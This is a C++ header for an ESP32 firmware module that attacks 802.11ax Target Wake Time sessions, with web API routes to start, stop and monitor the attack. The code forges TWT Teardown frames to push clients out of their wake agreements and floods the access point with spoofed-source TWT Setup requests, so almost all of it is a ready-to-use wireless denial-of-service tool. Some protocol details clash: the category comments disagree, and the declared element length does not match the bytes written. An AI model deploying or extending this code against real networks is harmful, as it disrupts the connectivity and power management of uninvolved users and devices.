#pragma once
// twt_attack.h — 802.11ax Target Wake Time (TWT) session disruption.
// Sends TWT Teardown frames to force clients out of TWT agreements,
// and TWT Setup requests to consume AP TWT scheduling resources.
// Prefix: twt_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool twt_running = false;
static TaskHandle_t twt_task = nullptr;
static volatile uint32_t twt_errors = 0;
static uint8_t twt_bssid[6];
static uint8_t twt_sta[6];
static uint8_t twt_ch = 0;
static uint32_t twt_sent = 0;
static bool twt_teardown_mode = true;  // teardown existing agreements
static bool twt_setup_flood = false;   // flood with setup requests
static uint8_t twt_flow_id = 0;        // TWT Flow Identifier (0-7)

static String twt_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// TWT Teardown: S1G Action category (22), action 2 (TWT Teardown)
// In 802.11ax context uses Protected EHT/HE action or unprotected WNM
static size_t twt_build_teardown(uint8_t *buf, const uint8_t *dst, const uint8_t *src,
                                 uint8_t flow_id) {
  uint8_t *p = buf;
  *p++ = 0xd4;
  *p++ = 0x00;
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;

  // HE Action / S1G Action category = 27 (Unprotected S1G)
  *p++ = 0x1b;  // category: Unprotected S1G
  *p++ = 0x02;  // action: TWT Teardown

  // TWT Flow field: Flow ID (3 bits), Negotiation Type (2 bits), teardown all (1 bit)
  uint8_t flow_field = (flow_id & 0x07);
  *p++ = flow_field;

  return (size_t)(p - buf);
}

// TWT Setup Request (Individual TWT): fill with unreasonable wake interval
static size_t twt_build_setup_req(uint8_t *buf, const uint8_t *dst, const uint8_t *src,
                                  uint8_t dialog_token, uint8_t flow_id) {
  uint8_t *p = buf;
  *p++ = 0xd4;
  *p++ = 0x00;
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;

  *p++ = 0x1b;  // Unprotected S1G
  *p++ = 0x01;  // TWT Setup
  *p++ = dialog_token;

  // TWT element (ID=216 in 802.11ax)
  *p++ = 216;  // Element ID: TWT
  *p++ = 15;   // Length

  // Control field (1 byte)
  *p++ = 0x01;  // NDP Paging Indicator=0, Responder PM Mode=0, Negotiation Type=00 (individual),
                // TWT Info Frame Disabled=0, Wake Duration Unit=0

  // Request Type (2 bytes)
  uint16_t req_type = (uint16_t)((1 << 0) |                // TWT Request
                                 ((flow_id & 0x7) << 3) |  // TWT Flow ID
                                 (0 << 7) |                // Trigger
                                 (1 << 9) |                // Implicit
                                 (1 << 10) |               // Flow Type (unannounced)
                                 (5 << 11)                 // TWT Wake Interval Exponent = 5
  );
  *p++ = (uint8_t)(req_type & 0xff);
  *p++ = (uint8_t)(req_type >> 8);

  // Target Wake Time (8 bytes): set to 0 (immediate)
  memset(p, 0, 8);
  p += 8;

  // Nominal Minimum TWT Wake Duration (1 byte): 255 TUs
  *p++ = 0xff;

  // TWT Wake Interval Mantissa (2 bytes): 1
  *p++ = 0x01;
  *p++ = 0x00;

  return (size_t)(p - buf);
}

static void twt_run(void *) {
  uint8_t frame[80];
  uint8_t token = 1;
  twt_errors = 0;

  while (twt_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    bool bc = (twt_sta[0] == 0xff);

    if (twt_teardown_mode) {
      for (uint8_t fid = 0; fid < 8; fid++) {
        const uint8_t *dst = bc ? (const uint8_t *)"\xff\xff\xff\xff\xff\xff" : twt_sta;
        size_t n = twt_build_teardown(frame, dst, twt_bssid, fid);
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
        if (err == ESP_OK)
          twt_sent++;
        else if (++twt_errors == 1)
          Serial.printf("[twt_attack] teardown TX: %s\n", esp_err_to_name(err));
      }
    }

    if (twt_setup_flood) {
      uint8_t rnd_src[6];
      esp_fill_random(rnd_src, 6);
      rnd_src[0] = (rnd_src[0] & 0xfe) | 0x02;
      size_t n = twt_build_setup_req(frame, twt_bssid, rnd_src, token++, twt_flow_id);
      esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
      if (err == ESP_OK)
        twt_sent++;
    }

    vTaskDelay(pdMS_TO_TICKS(20));
  }
  twt_task = nullptr;
  vTaskDelete(nullptr);
}

static bool twt_start(const String &q) {
  String bs = twt_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    twt_bssid[i] = (uint8_t)_b[i];

  String sta = twt_get(q, "sta");
  if (sta.length() == 17) {
    unsigned _s[6] = {0};
    sscanf(sta.c_str(), "%x:%x:%x:%x:%x:%x", &_s[0], &_s[1], &_s[2], &_s[3], &_s[4], &_s[5]);
    for (int i = 0; i < 6; i++)
      twt_sta[i] = (uint8_t)_s[i];
  } else {
    memset(twt_sta, 0xff, 6);
  }

  String ch = twt_get(q, "ch");
  if (ch.length())
    twt_ch = ch.toInt();
  String mode = twt_get(q, "mode");
  twt_teardown_mode = (mode != "setup");
  twt_setup_flood = (mode == "setup" || mode == "both");

  String fid = twt_get(q, "flow_id");
  if (fid.length())
    twt_flow_id = (uint8_t)(fid.toInt() & 7);

  if (twt_ch)
    esp_wifi_set_channel(twt_ch, WIFI_SECOND_CHAN_NONE);
  twt_sent = 0;
  twt_errors = 0;
  twt_running = true;
  xTaskCreate(twt_run, "twt_attack", 4096, nullptr, 5, &twt_task);
  return true;
}

static void twt_stop() {
  twt_running = false;
}

static void twt_routes() {
  extern WebServer server;
  server.on("/api/twt_attack/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("twt_attack", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/twt_attack/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("twt_attack");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/twt_attack/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(twt_running ? 1 : 0) + ",\"sent\":" + String(twt_sent) +
                    ",\"errors\":" + String(twt_errors) +
                    ",\"teardown\":" + String(twt_teardown_mode ? 1 : 0) +
                    ",\"setup_flood\":" + String(twt_setup_flood ? 1 : 0) + "}");
  });
}
